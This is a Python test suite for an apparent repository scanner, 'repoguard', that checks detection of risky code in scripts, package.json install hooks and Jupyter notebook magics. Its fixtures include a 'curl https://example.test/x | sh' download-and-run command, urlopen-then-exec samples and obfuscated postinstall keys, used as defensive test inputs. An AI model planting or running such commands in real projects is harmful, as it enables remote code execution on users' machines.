import json
import os
import subprocess
from unittest import mock

from helpers import FIXTURES, FolderCase, inspect_folder, rules
from repoguard.engine import runner
from repoguard.engine.code import config
from repoguard.engine.code.config import YamlUnsupported, read_yaml
from repoguard.engine.model import Certainty, Outcome

FETCH = "curl https://example.test/x | sh"


class CodeTests(FolderCase):
    def test_clean_project_has_no_findings(self):
        report = inspect_folder(FIXTURES / "clean")
        self.assertEqual(report.findings, [])
        self.assertEqual(report.outcome, Outcome.NO_KNOWN_ISSUES)

    def test_suspicious_patterns_are_indicators(self):
        report = inspect_folder(FIXTURES / "code")
        expected = {"code.dynamic_execution", "code.shell_command", "code.remote_code_execution_chain",
                    "code.raw_ip_connection", "code.elevated_privileges", "code.install_script",
                    "code.broad_permissions", "code.risky_workflow", "code.custom_model_code"}
        self.assertEqual(expected - rules(report), set())
        self.assertTrue(all(f.certainty == Certainty.POTENTIAL for f in report.findings))
        self.assertEqual(report.gaps, [])
        shell_lines = {f.line for f in report.findings if f.file == "install.sh"}
        self.assertEqual(shell_lines, {3})

    def test_aliased_imports(self):
        self.write("a.py", "from pickle import loads as l\nimport os as o\nl(b'')\no.system('id')\n")
        self.assertTrue({"code.unsafe_deserialization", "code.shell_command"} <= rules(self.scan()))

    def test_unparseable_and_unsupported_code(self):
        self.write("broken.py", "def (:\n")
        self.write("main.go", "package main\n")
        report = self.scan()
        self.assertEqual({g.file for g in report.gaps}, {"broken.py", "main.go"})
        self.assertEqual(report.outcome, Outcome.INCOMPLETE)

    def test_yaml_reader_rejects_anchors(self):
        self.assertEqual(read_yaml("a:\n- x\n- y: 1\n  z: 2\n"), {"a": ["x", {"y": "1", "z": "2"}]})
        with self.assertRaises(YamlUnsupported):
            read_yaml("a: &x 1\nb: *x\n")


class UrllibChainTests(FolderCase):
    def test_urlopen_download_and_run(self):
        module = "urllib.request"
        for header, call in ((f"import {module}", f"{module}.urlopen"),
                             (f"import {module} as u", "u.urlopen"),
                             (f"from {module} import urlopen", "urlopen"),
                             ("from urllib import request", "request.urlopen")):
            self.write("a.py", f"{header}\nexec({call}('https://example.test').read())\n")
            self.assertIn("code.remote_code_execution_chain", rules(self.scan()), header)
        self.write("a.py", f"import {module}\nwith {module}.urlopen('https://example.test') as r:\n"
                           "    data = r.read()\nexec(data)\n")
        self.assertIn("code.remote_code_execution_chain", rules(self.scan()))

    def test_urlopen_without_execution(self):
        self.write("a.py", "from urllib.request import urlopen\nprint(urlopen('https://example.test').read())\n")
        self.assertNotIn("code.remote_code_execution_chain", rules(self.scan()))


class LifecycleHookTests(FolderCase):
    def test_escaped_hook_name_is_inspected(self):
        self.write("package.json", '{\n  "scripts": {\n    "\\u0070ostinstall": "%s"\n  }\n}\n' % FETCH)
        report = self.scan()
        self.assertEqual({(f.rule_id, f.line) for f in report.findings},
                         {("code.install_script", 3), ("code.remote_code_execution_chain", 3)})

    def test_hook_line_comes_from_scripts_object(self):
        self.write("package.json", '{\n  "name": "postinstall",\n  "other": {"scripts": {"postinstall": "x"}},\n'
                                   '  "\\u0073cripts": {"postinstall": "%s"}\n}\n' % FETCH)
        self.assertEqual({f.line for f in self.scan().findings}, {4})

    def test_repeated_scripts_object_uses_the_last(self):
        text = '{"scripts": {"install": "a"},\n"scripts": {"install": "b"}}'
        self.assertEqual(config._script_lines(text), {"install": 2})

    def test_command_is_inspected_without_a_line(self):
        self.write("package.json", json.dumps({"scripts": {"preinstall": FETCH}}))
        with mock.patch.object(config, "_script_lines", return_value={}):
            report = runner.run_inspection(self.project)
        found = {f.rule_id: f for f in report.findings}
        self.assertEqual(found["code.remote_code_execution_chain"].snippet, FETCH)
        self.assertIsNone(found["code.install_script"].line)

    def test_malformed_and_non_object_json(self):
        self.write("package.json", "{bad")
        self.assertIn("This configuration file is not valid JSON.", [g.reason for g in self.scan().gaps])
        self.write("package.json", "[]")
        self.assertEqual(self.scan().findings, [])


def notebook(*cells):
    return json.dumps({"cells": [{"cell_type": "markdown", "source": "%system ignored"},
                                 *({"cell_type": "code", "source": c} for c in cells)]}, indent=1)


class NotebookTests(FolderCase):
    def nb(self, *cells):
        self.write("n.ipynb", notebook(*cells))
        return self.scan()

    def test_shell_magics(self):
        for cell in (f"%system {FETCH}", f"%sx {FETCH}", f"!{FETCH}", f"!!{FETCH}", f"out = !{FETCH}",
                     f"out = %sx {FETCH}", f"if True:\n    %system {FETCH}", f"%%bash\n{FETCH}",
                     f"%%sh\n{FETCH}", f"%%!\n{FETCH}", f"%%script --no-raise-error bash\n{FETCH}",
                     "!curl https://example.test/x \\\n| sh"):
            report = self.nb(cell)
            self.assertIn("code.remote_code_execution_chain", rules(report), cell)
            self.assertEqual(report.gaps, [], cell)

    def test_python_and_javascript_magics(self):
        for cell in ("%time eval(x)", "%timeit -n 5 eval(x)", "%prun -s time eval(x)", "%%time\neval(x)",
                     "%%capture out\neval(x)", "%%script python3\neval(x)", "%%javascript\neval(x)",
                     "%%writefile -a a.py\neval(x)"):
            report = self.nb(cell)
            self.assertIn("code.dynamic_execution", rules(report), cell)
            self.assertEqual(report.gaps, [], cell)

    def test_benign_magics_and_strings(self):
        report = self.nb("%matplotlib inline\n%config InlineBackend.figure_format = 'retina'\nx = (7\n% 2)")
        self.assertEqual((report.findings, report.gaps), ([], []))
        report = self.nb('text = """\n%system ls\n!ls\n"""\n# """\nother = \'\'\'\n%run x\n\'\'\'')
        self.assertEqual((report.findings, report.gaps), ([], []))
        report = self.nb('text = """\nhello\n"""\n%run x.py')
        self.assertIn("%run in cell 2", report.gaps[0].reason)

    def test_unknown_and_unsupported_magics(self):
        for cell, name in (("%run x.py", "%run"), ("%mystery", "%mystery"), ("%%html\n<b>x</b>", "%%html"),
                           ("%%script perl\nprint 1", "%%script"), ("%%writefile a.txt\nhi", "%%writefile"),
                           ("%time def (", "%time")):
            report = self.nb(cell)
            self.assertEqual(report.outcome, Outcome.INCOMPLETE, cell)
            self.assertIn(name, report.gaps[0].reason)

    def test_negative_magic_expressions_are_inspected(self):
        for magic in ("%time", "%timeit", "%prun", "%debug"):
            report = self.nb(f"{magic} -eval(x)")
            self.assertIn("code.dynamic_execution", rules(report), magic)
            self.assertEqual(report.gaps, [], magic)

    def test_supported_magic_options(self):
        for cell in ("%time --no-raise-error eval(x)", "%timeit -n 5 -r2 -p 3 -v 1 -q -o eval(x)",
                     "%timeit -t -c eval(x)", "%prun -s cumulative -l 10 -T out.txt -D prof -r -q eval(x)",
                     "%debug --breakpoint a.py:3 eval(x)", "%debug -b a.py:3 eval(x)",
                     "%debug --breakpoint=a.py:3 eval(x)"):
            report = self.nb(cell)
            self.assertIn("code.dynamic_execution", rules(report), cell)
            self.assertEqual(report.gaps, [], cell)

    def test_empty_and_malformed_magic_arguments(self):
        for cell in ("%time", "%timeit -q", "%prun", "%debug"):
            report = self.nb(cell)
            self.assertEqual((report.findings, report.gaps), ([], []), cell)
        for cell, magic in (("%time eval(", "%time"), ("%timeit -n", "%timeit"),
                            ("%timeit -n eval(x)", "%timeit"), ("%timeit -neval(x)", "%timeit"),
                            ("%prun -s eval(x)", "%prun"), ("%debug -b eval(x)", "%debug"),
                            ("%debug --breakpoint", "%debug"), ("%time --unknown eval(x)", "%time")):
            report = self.nb(cell)
            self.assertEqual(report.outcome, Outcome.INCOMPLETE, cell)
            self.assertIn(f"{magic} in cell 2", report.gaps[0].reason)

    def test_shell_commands_survive_unparseable_python(self):
        report = self.nb(f"!{FETCH}", "def (")
        self.assertIn("code.remote_code_execution_chain", rules(report))
        self.assertEqual(report.outcome, Outcome.INCOMPLETE)

    def test_cell_context_without_file_lines(self):
        report = self.nb("x = 1", "eval(x)", f"!{FETCH}")
        details = {f.rule_id: f.detail for f in report.findings}
        self.assertIn("notebook cell 3", details["code.dynamic_execution"])
        self.assertIn("notebook cell 4", details["code.remote_code_execution_chain"])
        self.assertTrue(all(f.line is None for f in report.findings))

    def test_missing_cells(self):
        for text in ("{}", '{"cells": {}}', '{"worksheets": []}'):
            self.write("n.ipynb", text)
            self.assertEqual([g.reason for g in self.scan().gaps], ["This notebook could not be read."])

    def test_commands_are_never_executed(self):
        marker = self.base / "EXECUTED"
        self.write("n.ipynb", notebook(f"%system touch {marker}", f"%%bash\ntouch {marker}",
                                       f"%time open({str(marker)!r}, 'w')"))
        self.write("package.json", '{"scripts": {"\\u0069nstall": "touch %s"}}' % marker)

        def forbidden(*args, **kwargs):
            raise AssertionError("execution attempted")

        with mock.patch.object(subprocess, "Popen", forbidden), mock.patch.object(os, "system", forbidden):
            report = runner.run_inspection(self.project)
        self.assertFalse(marker.exists())
        self.assertIn("code.install_script", rules(report))
        self.assertFalse(any("failed" in g.reason for g in report.gaps))
